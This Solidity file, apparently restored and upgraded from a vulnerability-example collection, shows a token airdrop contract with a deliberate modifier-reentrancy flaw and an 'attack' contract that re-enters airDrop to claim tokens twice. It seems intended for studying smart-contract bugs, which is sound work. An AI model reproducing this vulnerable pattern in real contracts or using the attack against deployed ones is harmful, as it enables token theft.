// SPDX-License-Identifier: UNLICENSED
// Restored from AST - Target version: 0.8.1
// Original source: modifier_reentrancy.0.7.sol
// Applied upgraders: SafeMathRemovalUpgrader, ExponentiationAssociativityUpgrader, AssertPanicUpgrader, BytesEncodingCheckUpgrader, ConstantPrecisionUpgrader, ByteToBytes1Upgrader, addressBytesConversion, addressLiteralConversion, intLiteralConversion, enumLiteralConversion, addressPayableConversion, explicitTypeConversion, payableConversion, intBytesConversion, contractUintConversion, functionCallOptions, globalLogFunctions, largeEnum, reservedIdentifiers, txOriginMsgSender, addressLiteralToPayable, stringEscape, uintToAddressPayable, contractToAddressPayable, chainidView, unaryNegationUint, AbiEncoderV2Removal, stackDepthReducer
pragma solidity ^0.8.1;

contract ModifierEntrancy {
    mapping(address => uint) public tokenBalance;
    string internal constant name = "Nu Token";

    modifier supportsToken() {
        require(keccak256(abi.encodePacked("Nu Token")) == Bank(msg.sender).supportsToken());
        _;
    }

    modifier hasNoBalance() {
        require(tokenBalance[msg.sender] == 0);
        _;
    }

    function airDrop() public hasNoBalance() supportsToken() {
        tokenBalance[msg.sender] += 20;
    }
}

contract Bank {
    function supportsToken() external pure returns (bytes32) {
        return (keccak256(abi.encodePacked("Nu Token")));
    }
}

contract attack {
    bool internal hasBeenCalled;

    function supportsToken() external returns (bytes32) {
        if (!hasBeenCalled) {
            hasBeenCalled = true;
            ModifierEntrancy(msg.sender).airDrop();
        }
        return (keccak256(abi.encodePacked("Nu Token")));
    }

    function call(address token) public {
        ModifierEntrancy(token).airDrop();
    }

    receive() external payable {}

}